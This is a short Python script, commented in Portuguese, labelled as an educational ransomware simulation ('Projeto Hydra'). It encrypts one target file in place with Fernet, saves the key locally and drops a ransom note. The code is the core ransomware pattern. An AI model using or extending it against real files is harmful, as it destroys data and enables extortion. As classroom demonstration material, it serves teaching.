from cryptography.fernet import Fernet

# 1. Cria a chave e salva em "chave.key"
chave = Fernet.generate_key()
open("chave.key", "wb").write(chave)

# 2. Lê o arquivo original
texto = open("arquivos_alvo/relatorio.txt", "rb").read()

# 3. Criptografa e sobrescreve o arquivo
criptografado = Fernet(chave).encrypt(texto)
open("arquivos_alvo/relatorio.txt", "wb").write(criptografado)

print("Arquivo criptografado com sucesso!")

# 4. Cria a mensagem de resgate simulada
mensagem = "SEUS ARQUIVOS FORAM CRIPTOGRAFADOS! (Simulacao Educacional - Projeto Hydra)\nUse descriptografar.py com a chave correta para restaurar."
open("arquivos_alvo/LEIA_ME_RESGATE.txt", "w").write(mensagem)
